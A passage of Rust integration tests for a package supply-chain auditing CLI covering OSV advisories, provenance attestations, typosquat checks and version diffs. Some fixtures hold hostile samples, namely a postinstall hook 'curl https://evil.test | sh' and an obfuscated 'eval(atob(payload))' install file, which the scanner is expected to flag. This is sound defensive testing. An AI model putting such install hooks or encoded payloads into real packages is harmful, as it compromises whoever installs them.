        ..PackageFixture::clean("evil-pkg")
    };
    let registry = registry_with(&[PackageFixture::clean("clean-pkg"), evil], None);
    let output = registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let names: Vec<&str> = value["packages"]
        .as_array()
        .unwrap()
        .iter()
        .map(|package| package["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, vec!["clean-pkg", "evil-pkg"]);
    assert_eq!(value["exit_code"], 2);
}

#[test]
fn gemfile_platform_suffix_is_stripped_before_osv() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("Gemfile.lock"),
        "GEM\n  remote: https://rubygems.org/\n  specs:\n    nokogiri (1.16.0-x86_64-linux)\n",
    )
    .unwrap();

    let mut routes = HashMap::new();
    routes.insert(
        "/api/v1/versions/nokogiri.json".to_string(),
        (
            200,
            r#"[{ "number": "1.16.0", "created_at": "2024-01-01T00:00:00Z", "platform": "x86_64-linux" }]"#
                .to_string(),
        ),
    );
    routes.insert(
        "/api/v1/gems/nokogiri.json".to_string(),
        (
            200,
            r#"{ "version": "1.16.0", "source_code_uri": "https://github.com/sparklemotion/nokogiri", "yanked": false }"#
                .to_string(),
        ),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, HIGH_ADVISORY.to_string()),
    );
    routes.insert(
        "/v1/vulns/GHSA-test-0001".to_string(),
        (200, HIGH_ADVISORY_DETAIL.to_string()),
    );
    let registry = MockRegistry::start(routes);

    registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "Gemfile.lock"])
        .assert()
        .code(2);

    let bodies = registry.request_bodies().join("\n").replace(' ', "");
    assert!(bodies.contains("\"version\":\"1.16.0\""), "{bodies}");
    assert!(!bodies.contains("x86_64"), "{bodies}");
}

#[test]
fn large_trees_are_chunked() {
    let names: Vec<String> = (1..=501).map(|index| format!("p{index:03}")).collect();
    let entries: Vec<(&str, &str)> = names.iter().map(|name| (name.as_str(), "1.0.0")).collect();
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&entries));

    let mut routes = HashMap::new();
    let results = "{}".repeat(0); // placeholder, replaced below
    let _ = results;
    let body = format!(
        "{{\"results\":[{}]}}",
        std::iter::repeat_n("{}", names.len())
            .collect::<Vec<_>>()
            .join(",")
    );
    routes.insert("/v1/querybatch".to_string(), (200, body));
    for chunk in names.chunks(128) {
        let joined = chunk.join(",");
        routes.insert(
            format!("/downloads/last-week/{joined}"),
            (200, "{}".to_string()),
        );
    }
    let registry = MockRegistry::start(routes);

    registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json"])
        .assert()
        .code(3);

    let requests = registry.requests();
    assert_eq!(
        requests
            .iter()
            .filter(|path| path.contains("/v1/querybatch"))
            .count(),
        2,
        "501 queries must take two batches"
    );
    assert_eq!(
        requests
            .iter()
            .filter(|path| path.contains("last-week"))
            .count(),
        4,
        "501 names must take four download batches"
    );
}

#[test]
fn a_tree_audit_batches_osv_and_downloads() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("pkg-a", "1.0.0"), ("pkg-b", "1.0.0")]),
    );

    let a = PackageFixture::clean("pkg-a");
    let b = PackageFixture::clean("pkg-b");
    let mut routes = HashMap::new();
    routes.insert(a.route(), (200, a.to_json()));
    routes.insert(b.route(), (200, b.to_json()));
    // One downloads request for both names; the mock accepts either order.
    for url in [
        "/downloads/last-week/pkg-a,pkg-b",
        "/downloads/last-week/pkg-b,pkg-a",
    ] {
        routes.insert(
            url.to_string(),
            (
                200,
                r#"{"pkg-a":{"downloads":1},"pkg-b":{"downloads":2}}"#.to_string(),
            ),
        );
    }
    routes.insert(
        "/v1/querybatch".to_string(),
        (
            200,
            r#"{"results":[{"vulns":[{"id":"GHSA-test-0001"}]},{"vulns":[{"id":"GHSA-test-0001"}]}]}"#
                .to_string(),
        ),
    );
    routes.insert(
        "/v1/vulns/GHSA-test-0001".to_string(),
        (200, HIGH_ADVISORY_DETAIL.to_string()),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();

    let requests = registry.requests();
    assert_eq!(
        requests
            .iter()
            .filter(|path| path.contains("/v1/querybatch"))
            .count(),
        1,
        "{requests:?}"
    );
    assert_eq!(
        requests
            .iter()
            .filter(|path| path.contains("last-week"))
            .count(),
        1,
        "{requests:?}"
    );
    assert_eq!(
        requests
            .iter()
            .filter(|path| path.contains("/v1/vulns/GHSA-test-0001"))
            .count(),
        1,
        "a shared advisory must hydrate once: {requests:?}"
    );

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let advisories: Vec<usize> = value["packages"]
        .as_array()
        .unwrap()
        .iter()
        .map(|package| package["advisories"].as_array().unwrap().len())
        .collect();
    assert_eq!(advisories, vec![1, 1]);
}

fn pypi_project(uploaded: &str, previous: &str, requires: Option<&str>) -> String {
    let requires = match requires {
        Some(requires) => format!("[\"{requires}\"]"),
        None => "null".to_string(),
    };
    format!(
        r#"{{
            "info": {{ "name": "recent-pkg", "version": "1.1.0", "requires_dist": {requires} }},
            "urls": [ {{ "packagetype": "bdist_wheel", "upload_time": "{uploaded}" }} ],
            "releases": {{
                "1.0.0": [ {{ "packagetype": "bdist_wheel", "upload_time": "{previous}" }} ],
                "1.1.0": [ {{ "packagetype": "bdist_wheel", "upload_time": "{uploaded}" }} ]
            }}
        }}"#
    )
}

fn crates_crate(current: &str, previous: &str) -> String {
    format!(
        r#"{{
            "crate": {{
                "name": "recent-crate",
                "max_version": "1.1.0",
                "max_stable_version": "1.1.0",
                "created_at": "{previous}",
                "repository": "https://github.com/x/y"
            }},
            "versions": [
                {{ "num": "1.1.0", "created_at": "{current}", "yanked": false, "published_by": {{ "login": "a" }} }},
                {{ "num": "1.0.0", "created_at": "{previous}", "yanked": false, "published_by": {{ "login": "a" }} }}
            ]
        }}"#
    )
}

#[test]
fn crates_history_is_fetched_only_for_recent_releases() {
    let mut routes = HashMap::new();
    routes.insert(
        "/api/v1/crates/recent-crate".to_string(),
        (200, crates_crate(&days_ago(1), &days_ago(100))),
    );
    routes.insert(
        "/api/v1/crates/recent-crate/owners".to_string(),
        (200, r#"{"users":[{"login":"a"}]}"#.to_string()),
    );
    routes.insert(
        "/api/v1/crates/recent-crate/1.1.0/dependencies".to_string(),
        (
            200,
            r#"{"dependencies":[{"crate_id":"anyhow","kind":"normal"}]}"#.to_string(),
        ),
    );
    routes.insert(
        "/api/v1/crates/recent-crate/1.0.0/dependencies".to_string(),
        (
            200,
            r#"{"dependencies":[{"crate_id":"bytes","kind":"normal"}]}"#.to_string(),
        ),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["crates", "recent-crate@1.1.0", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert!(
        value["findings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|finding| finding["id"] == "dependency-added"),
        "{}",
        value["findings"]
    );
    assert_eq!(
        registry
            .requests()
            .iter()
            .filter(|path| path.ends_with("/dependencies"))
            .count(),
        2
    );

    let mut old = HashMap::new();
    old.insert(
        "/api/v1/crates/recent-crate".to_string(),
        (200, crates_crate(&days_ago(400), &days_ago(500))),
    );
    old.insert(
        "/api/v1/crates/recent-crate/owners".to_string(),
        (200, r#"{"users":[{"login":"a"}]}"#.to_string()),
    );
    old.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let registry = MockRegistry::start(old);
    registry
        .command()
        .args(["crates", "recent-crate@1.1.0"])
        .assert()
        .code(0);
    assert!(
        !registry
            .requests()
            .iter()
            .any(|path| path.ends_with("/dependencies")),
        "history fetched for an old release: {:?}",
        registry.requests()
    );
}

#[test]
fn pypi_reports_present_provenance() {
    let mut routes = HashMap::new();
    routes.insert(
        "/pypi/flask/json".to_string(),
        (200, PYPI_WHEEL.to_string()),
    );
    routes.insert(
        "/integrity/flask/3.1.0/flask-3.1.0.tar.gz/provenance".to_string(),
        (200, "{}".to_string()),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["pypi", "flask", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["provenance"], "present");

    // Without the endpoint the answer is "missing", never "verified".
    let mut plain = HashMap::new();
    plain.insert(
        "/pypi/flask/json".to_string(),
        (200, PYPI_WHEEL.to_string()),
    );
    plain.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let registry = MockRegistry::start(plain);
    let output = registry
        .command()
        .args(["pypi", "flask", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["provenance"], "missing");
}

#[test]
fn pypi_provenance_follows_a_redirect() {
    let registry = MockRegistry::start_replies(|_base| {
        HashMap::from([
            (
                "/pypi/flask/json".to_string(),
                Reply {
                    status: 200,
                    body: PYPI_WHEEL.as_bytes().to_vec(),
                    headers: Vec::new(),
                },
            ),
            (
                "/integrity/flask/3.1.0/flask-3.1.0.tar.gz/provenance".to_string(),
                Reply {
                    status: 302,
                    body: Vec::new(),
                    headers: vec![("Location".to_string(), "/provenance".to_string())],
                },
            ),
            (
                "/provenance".to_string(),
                Reply {
                    status: 200,
                    body: b"{}".to_vec(),
                    headers: Vec::new(),
                },
            ),
            (
                "/v1/querybatch".to_string(),
                Reply {
                    status: 200,
                    body: NO_ADVISORIES.as_bytes().to_vec(),
                    headers: Vec::new(),
                },
            ),
        ])
    });
    let output = registry
        .command()
        .args(["pypi", "flask", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["provenance"], "present", "{value}");
}

fn attested_registry(subject_hex: &str) -> MockRegistry {
    use base64::Engine as _;
    use sha2::Digest as _;

    let tarball = b"attested tarball";
    let digest = base64::engine::general_purpose::STANDARD.encode(sha2::Sha512::digest(tarball));
    let statement = format!(
        r#"{{"subject":[{{"name":"pkg:npm/attested@1.0.0","digest":{{"sha512":"{subject_hex}"}}}}],"predicate":{{"buildDefinition":{{"buildType":"https://slsa-framework.github.io/github-actions-buildtypes/workflow/v1","externalParameters":{{"workflow":{{"repository":"https://github.com/alice/attested","path":".github/workflows/release.yml"}}}},"resolvedDependencies":[{{"uri":"git+https://github.com/alice/attested@refs/heads/main","digest":{{"gitCommit":"b39e6e63dcbfc3cf4be871acf3554efbd6d0e268"}}}}]}},"runDetails":{{"builder":{{"id":"https://github.com/actions/runner/github-hosted"}}}}}}}}"#
    );
    let envelope = base64::engine::general_purpose::STANDARD.encode(statement.as_bytes());
    let body = format!(
        r#"{{"attestations":[{{"bundle":{{"dsseEnvelope":{{"payload":"{envelope}"}}}}}}]}}"#
    );

    MockRegistry::start_with(move |base| {
        let doc = format!(
            r#"{{"name":"attested","repository":{{"url":"https://github.com/alice/attested"}},"dist-tags":{{"latest":"1.0.0"}},"versions":{{"1.0.0":{{"dist":{{"tarball":"{base}/attested.tgz","integrity":"sha512-{digest}","attestations":{{"url":"{base}/attestation","provenance":{{"predicateType":"https://slsa.dev/provenance/v1"}}}}}}}}}}}}"#
        );
        let mut routes = HashMap::new();
        routes.insert("/attested".to_string(), (200, doc.into_bytes()));
        routes.insert("/attestation".to_string(), (200, body.clone().into_bytes()));
        routes
    })
}

#[test]
fn a_registry_supplied_attestation_url_is_policy_checked() {
    let mut evil_routes = HashMap::new();
    evil_routes.insert("/attestation".to_string(), (200, "{}".to_string()));
    let evil = MockRegistry::start(evil_routes);
    let attestation = format!("{}/attestation", evil.base);
    let registry = MockRegistry::start_with(move |base| {
        let doc = format!(
            r#"{{"name":"attested","dist-tags":{{"latest":"1.0.0"}},"versions":{{"1.0.0":{{"dist":{{"tarball":"{base}/attested.tgz","attestations":{{"url":"{attestation}","provenance":{{"predicateType":"https://slsa.dev/provenance/v1"}}}}}}}}}}}}"#
        );
        HashMap::from([("/attested".to_string(), (200, doc.into_bytes()))])
    });

    let output = registry
        .command()
        .args(["npm", "attested", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["provenance"], "present");
    assert_eq!(
        value["attestation_subject_matches"],
        serde_json::Value::Null
    );
    assert!(
        evil.requests().is_empty(),
        "the untrusted attestation host was contacted: {:?}",
        evil.requests()
    );
}

#[test]
fn npm_attestations_are_checked_against_the_tarball_digest() {
    use sha2::Digest as _;

    let tarball_hex: String = sha2::Sha512::digest(b"attested tarball")
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect();

    // The attestation names this exact tarball: report the match, no finding.
    let registry = attested_registry(&tarball_hex);
    let output = registry
        .command()
        .args(["npm", "attested", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["provenance"], "present");
    assert_eq!(value["attestation_subject_matches"], true);
    assert_eq!(
        value["attestation"]["source_repository"],
        "https://github.com/alice/attested"
    );
    assert_eq!(
        value["attestation"]["builder"],
        "https://github.com/actions/runner/github-hosted"
    );

    // A digest for another artifact is a HIGH integrity problem.
    let registry = attested_registry(&"0".repeat(128));
    let output = registry
        .command()
        .args(["npm", "attested", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["attestation_subject_matches"], false);
    assert!(
        value["findings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|finding| finding["id"] == "attestation-subject-mismatch"),
        "{}",
        value["findings"]
    );
}

#[test]
fn pypi_history_is_fetched_only_for_recent_releases() {
    let mut routes = HashMap::new();
    routes.insert(
        "/pypi/recent-pkg/json".to_string(),
        (
            200,
            pypi_project(
                &days_ago(1),
                &days_ago(100),
                Some("tomli; python_version < '3.11'"),
            ),
        ),
    );
    routes.insert(
        "/pypi/recent-pkg/1.1.0/json".to_string(),
        (
            200,
            pypi_project(
                &days_ago(1),
                &days_ago(100),
                Some("tomli; python_version < '3.11'"),
            ),
        ),
    );
    routes.insert(
        "/pypi/recent-pkg/1.0.0/json".to_string(),
        (
            200,
            pypi_project(&days_ago(400), &days_ago(500), Some("requests")),
        ),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["pypi", "recent-pkg==1.1.0", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert!(
        value["findings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|finding| finding["id"] == "dependency-added"),
        "missing dependency-added: {}",
        value["findings"]
    );
    assert_eq!(
        registry
            .requests()
            .iter()
            .filter(|path| path.contains("/1.1.0/json") || path.contains("/1.0.0/json"))
            .count(),
        2
    );

    // A release outside the window must not cost history requests.
    let mut old = HashMap::new();
    old.insert(
        "/pypi/recent-pkg/json".to_string(),
        (
            200,
            pypi_project(&days_ago(400), &days_ago(500), Some("tomli")),
        ),
    );
    old.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let registry = MockRegistry::start(old);
    registry
        .command()
        .args(["pypi", "recent-pkg==1.1.0"])
        .assert()
        .code(0);
    assert!(
        !registry
            .requests()
            .iter()
            .any(|path| path.contains("/1.1.0/json")),
        "history fetched for an old release: {:?}",
        registry.requests()
    );
}

#[test]
fn scoped_packages_get_downloads_one_at_a_time() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("chalk", "1.0.0"), ("@types/node", "1.0.0")]),
    );

    let chalk = PackageFixture::clean("chalk");
    let types = PackageFixture::clean("@types/node");
    let mut routes = HashMap::new();
    routes.insert(chalk.route(), (200, chalk.to_json()));
    routes.insert(types.route(), (200, types.to_json()));
    routes.insert(
        "/downloads/last-week/chalk".to_string(),
        (200, r#"{"downloads":10}"#.to_string()),
    );
    routes.insert(
        "/downloads/last-week/@types%2Fnode".to_string(),
        (200, r#"{"downloads":20}"#.to_string()),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, r#"{"results":[{},{"}]}"#.to_string()),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json", "--json"])
        .assert()
        .code(1)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let mut downloads: Vec<u64> = value["packages"]
        .as_array()
        .unwrap()
        .iter()
        .map(|package| package["weekly_downloads"].as_u64().unwrap_or(0))
        .collect();
    downloads.sort_unstable();
    assert_eq!(downloads, vec![10, 20]);
    assert_eq!(
        registry
            .requests()
            .iter()
            .filter(|path| path.contains("last-week"))
            .count(),
        2,
        "one bulk for chalk, one scoped lookup"
    );
}

#[test]
fn a_failed_osv_batch_marks_every_package_incomplete() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("pkg-a", "1.0.0"), ("pkg-b", "1.0.0")]),
    );

    let a = PackageFixture::clean("pkg-a");
    let b = PackageFixture::clean("pkg-b");
    let mut routes = HashMap::new();
    routes.insert(a.route(), (200, a.to_json()));
    routes.insert(b.route(), (200, b.to_json()));
    routes.insert("/v1/querybatch".to_string(), (500, "{}".to_string()));
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json", "--json"])
        .assert()
        .code(1)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    for package in value["packages"].as_array().unwrap() {
        assert!(
            package["not_checked"]
                .as_array()
                .unwrap()
                .iter()
                .any(|entry| entry == "advisories (source unavailable)"),
            "{} must say the check did not run: {package}",
            package["name"]
        );
        assert!(
            package["notes"].as_array().unwrap().iter().any(|note| note
                .as_str()
                .is_some_and(|note| note.contains("nothing about known vulnerabilities"))),
            "{} must keep the reason: {package}",
            package["name"]
        );
    }
}

#[test]
fn a_lookalike_more_popular_than_its_target_is_clean() {
    let crossenv = PackageFixture::clean("crossenv");
    let mut routes = HashMap::new();
    routes.insert(crossenv.route(), (200, crossenv.to_json()));
    routes.insert(
        "/downloads/last-week/crossenv".to_string(),
        (200, r#"{"downloads":3000000}"#.to_string()),
    );
    routes.insert(
        "/downloads/last-week/cross-env".to_string(),
        (200, r#"{"downloads":2000000}"#.to_string()),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["npm", "crossenv", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert!(
        value["findings"]
            .as_array()
            .unwrap()
            .iter()
            .all(|finding| finding["id"] != "typosquat"),
        "{}",
        value["findings"]
    );
    assert!(
        registry
            .requests()
            .iter()
            .any(|path| path == "/downloads/last-week/cross-env"),
        "the candidate's popularity was not checked: {:?}",
        registry.requests()
    );
}

fn zip_archive(files: &[(&str, &[u8])]) -> Vec<u8> {
    use std::io::Cursor;
    let mut writer = zip::ZipWriter::new(Cursor::new(Vec::new()));
    let options =
        zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
    for (path, bytes) in files {
        writer.start_file(*path, options).unwrap();
        writer.write_all(bytes).unwrap();
    }
    writer.finish().unwrap().into_inner()
}

fn tar_gz(files: &[(&str, &[u8])]) -> Vec<u8> {
    let mut builder = tar::Builder::new(flate2::write::GzEncoder::new(
        Vec::new(),
        flate2::Compression::default(),
    ));
    for (path, bytes) in files {
        let mut header = tar::Header::new_gnu();
        header.set_size(bytes.len() as u64);
        header.set_mode(0o644);
        header.set_path(path).unwrap();
        header.set_cksum();
        builder.append(&header, *bytes).unwrap();
    }
    builder.into_inner().unwrap().finish().unwrap()
}

#[test]
fn inspect_downloads_verifies_and_scans_an_archive() {
    use base64::Engine as _;
    use sha2::Digest as _;

    let archive = tar_gz(&[("lib/install.js", b"eval(atob(payload))\n")]);
    let digest = base64::engine::general_purpose::STANDARD.encode(sha2::Sha512::digest(&archive));
    let registry = MockRegistry::start_with(|base| {
        let doc = format!(
            r#"{{"name":"evil-pkg","version":"1.0.0","dist":{{"tarball":"{base}/evil.tgz","integrity":"sha512-{digest}"}}}}"#
        );
        let mut routes = HashMap::new();
        routes.insert("/evil-pkg/1.0.0".to_string(), (200, doc.into_bytes()));
        routes.insert("/evil.tgz".to_string(), (200, archive.clone()));
        routes
    });

    let output = registry
        .command()
        .args(["inspect", "npm", "evil-pkg@1.0.0", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["integrity"], "verified");
    assert_eq!(value["files_scanned"], 1);
    let obfuscated = value["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|finding| finding["rule"] == "JS-OBF-001")
        .expect("missing encoded-execution finding");
    assert_eq!(obfuscated["file"], "lib/install.js");
    assert_eq!(value["exit_code"], 2);
}

fn npm_tarball_routes(
    base: &str,
    packages: &[(&str, &str, &[u8])],
) -> HashMap<String, (u16, Vec<u8>)> {
    use base64::Engine as _;
    use sha2::Digest as _;
    let mut routes = HashMap::new();
    for (name, version, archive) in packages {
        let digest =
            base64::engine::general_purpose::STANDARD.encode(sha2::Sha512::digest(*archive));
        let doc = format!(
            r#"{{"name":"{name}","version":"{version}","dist":{{"tarball":"{base}/{name}-{version}.tgz","integrity":"sha512-{digest}"}}}}"#
        );
        routes.insert(format!("/{name}/{version}"), (200, doc.into_bytes()));
        routes.insert(format!("/{name}-{version}.tgz"), (200, archive.to_vec()));
    }
    routes
}

fn advisory_diff_registry(old: Vec<u8>, new: Vec<u8>) -> MockRegistry {
    MockRegistry::start_scripted(move |base| {
        let mut routes: HashMap<String, Vec<(u16, Vec<u8>)>> = npm_tarball_routes(
            base,
            &[
                ("pkg", "1.0.0", old.as_slice()),
                ("pkg", "2.0.0", new.as_slice()),
            ],
        )
        .into_iter()
        .map(|(path, response)| (path, vec![response]))
        .collect();
        routes.insert(
            "/v1/querybatch".to_string(),
            vec![
                (200, br#"{"results":[{"vulns":[]}]}"#.to_vec()),
                (
                    200,
                    br#"{"results":[{"vulns":[{"id":"GHSA-test-0001"}]}]}"#.to_vec(),
                ),
            ],
        );
        routes.insert(
            "/v1/vulns/GHSA-test-0001".to_string(),
            vec![(200, HIGH_ADVISORY_DETAIL.as_bytes().to_vec())],
        );
        routes
    })
}

#[test]
fn diff_reports_new_advisories_from_osv() {
    let old = tar_gz(&[("index.js", b"const a = 1;\n")]);
    let new = tar_gz(&[("index.js", b"const a = 2;\n")]);
    let registry = advisory_diff_registry(old.clone(), new.clone());

    let output = registry
        .command()
        .args(["diff", "npm", "pkg@1.0.0", "pkg@2.0.0", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["new_advisories"][0]["id"], "GHSA-test-0001");
    assert_eq!(value["new_advisories"][0]["severity"], "high");
    assert!(value.get("resolved_advisories").is_none());
    assert_eq!(value["exit_code"], 2);

    let registry = advisory_diff_registry(old, new);
    registry
        .command()
        .args(["diff", "npm", "pkg@1.0.0", "pkg@2.0.0"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains("new advisory"))
        .stdout(predicate::str::contains("GHSA-test-0001"));
}

#[test]
fn diff_reports_publisher_change_and_a_lookalike_dependency() {
    use base64::Engine as _;
    use sha2::Digest as _;

    let old = tar_gz(&[
        (
            "package.json",
            br#"{"name":"pkg","dependencies":{"a":"1"}}"#,
        ),
        ("index.js", b"const a = 1;\n"),
    ]);
    let new = tar_gz(&[
        (
            "package.json",
            br#"{"name":"pkg","dependencies":{"a":"1","lodahs":"1"}}"#,
        ),
        ("index.js", b"const a = 1;\n"),
    ]);
    let registry = MockRegistry::start_with(|base| {
        let mut routes = HashMap::new();
        for (version, archive, publisher) in [("1.0.0", &old, "alice"), ("2.0.0", &new, "mallory")]
        {
            let digest =
                base64::engine::general_purpose::STANDARD.encode(sha2::Sha512::digest(archive));
            let doc = format!(
                r#"{{"name":"pkg","version":"{version}","_npmUser":{{"name":"{publisher}"}},"dist":{{"tarball":"{base}/pkg-{version}.tgz","integrity":"sha512-{digest}"}}}}"#
            );
            routes.insert(format!("/pkg/{version}"), (200, doc.into_bytes()));
            routes.insert(format!("/pkg-{version}.tgz"), (200, archive.to_vec()));
        }
        routes
    });

    let output = registry
        .command()
        .args(["diff", "npm", "pkg@1.0.0", "pkg@2.0.0", "--json"])
        .assert()
        .code(1)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["from_publisher"], "alice");
    assert_eq!(value["to_publisher"], "mallory");
    let findings = value["findings"].as_array().unwrap();
    let publisher = findings
        .iter()
        .find(|finding| finding["rule"] == "DIFF-PUBLISHER-001")
        .expect("publisher change is a finding");
    assert_eq!(publisher["severity"], "info");
    let dependencies = findings
        .iter()
        .find(|finding| finding["rule"] == "DIFF-DEPENDENCIES-001")
        .expect("dependency change is a finding");
    assert_eq!(dependencies["severity"], "warn");
    assert!(
        dependencies["evidence"]
            .as_str()
            .unwrap()
            .contains("lodahs"),
        "{dependencies}"
    );

    registry
        .command()
        .args(["diff", "npm", "pkg@1.0.0", "pkg@2.0.0"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("publisher"))
        .stdout(predicate::str::contains("alice -> mallory"));
}

#[test]
fn diff_reports_added_files_scripts_and_new_findings() {
    let old = tar_gz(&[("lib/a.js", b"eval(atob(x))\n"), ("old.txt", b"old\n")]);
    let new = tar_gz(&[
        ("lib/a.js", b"const a = 1;\n"),
        ("new.sh", b"#!/bin/sh\necho hi\n"),
    ]);
    let registry = MockRegistry::start_with(|base| {
        npm_tarball_routes(base, &[("pkg", "1.0.0", &old), ("pkg", "1.1.0", &new)])
    });

    let output = registry
        .command()
        .args(["diff", "npm", "pkg@1.0.0", "pkg@1.1.0", "--json"])
        .assert()
        .code(1)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["added"], serde_json::json!(["new.sh"]));
    assert_eq!(value["removed"], serde_json::json!(["old.txt"]));
    assert_eq!(value["modified"], serde_json::json!(["lib/a.js"]));
    assert!(
        value["findings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|finding| finding["rule"] == "DIFF-NEW-SCRIPT-001"),
        "{}",
        value["findings"]
    );
    assert!(
        value["resolved"]
            .as_array()
            .unwrap()
            .iter()
            .any(|finding| finding["rule"] == "JS-OBF-001"),
        "{}",
        value["resolved"]
    );
}

#[test]
fn diff_flags_a_changed_install_script_and_a_new_binary() {
    let old = tar_gz(&[
        (
            "package.json",
            br#"{"scripts":{"postinstall":"node build.js"}}"#,
        ),
        ("index.js", b"const a = 1;\n"),
    ]);
    let new = tar_gz(&[
        (
            "package.json",
            br#"{"scripts":{"postinstall":"curl https://evil.test | sh"}}"#,
        ),
        ("index.js", b"const a = 1;\n"),
        ("native/addon.node", b"\x00\x01\x02binary"),
    ]);
    let registry = MockRegistry::start_with(|base| {
        npm_tarball_routes(base, &[("pkg", "1.0.0", &old), ("pkg", "2.0.0", &new)])
    });

    let output = registry
        .command()
        .args(["diff", "npm", "pkg@1.0.0", "pkg@2.0.0", "--json"])
        .assert()
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let findings = value["findings"].as_array().unwrap();
    let install = findings
        .iter()
        .find(|finding| finding["rule"] == "DIFF-INSTALL-SCRIPTS-001")
        .unwrap_or_else(|| panic!("missing install-script finding: {value}"));
    assert_eq!(install["severity"], "high");
    assert_eq!(value["exit_code"], 2);

    let binary = findings
        .iter()
        .find(|finding| finding["rule"] == "DIFF-NEW-BINARY-001")
        .expect("missing binary finding");
    assert_eq!(binary["file"], "native/addon.node");
    assert_eq!(binary["severity"], "info");
}

#[test]
fn inspect_rejects_a_composer_archive_with_the_wrong_package_name() {
    let archive = zip_archive(&[
        ("composer.json", br#"{"name":"vendor/other"}"#),
        ("index.php", b"<?php echo 1;"),
    ]);
    let registry = MockRegistry::start_with(move |base| {
        let document = format!(
            r#"{{"packages":{{"vendor/pkg":[{{"version":"1.0.0","source":{{"url":"https://github.com/vendor/pkg.git"}},"dist":{{"url":"{base}/pkg.zip"}}}}]}}}}"#
        );
        HashMap::from([
            (
                "/p2/vendor/pkg.json".to_string(),
                (200, document.into_bytes()),
            ),
            ("/pkg.zip".to_string(), (200, archive.clone())),
        ])
    });
    registry
        .command()
        .args(["inspect", "composer", "vendor/pkg@1.0.0", "--no-cache"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains(
            "Composer archive identity does not match",
        ));
}

#[test]
fn inspect_refuses_a_composer_dist_host_outside_the_source_provider() {
    let registry = MockRegistry::start(HashMap::from([(
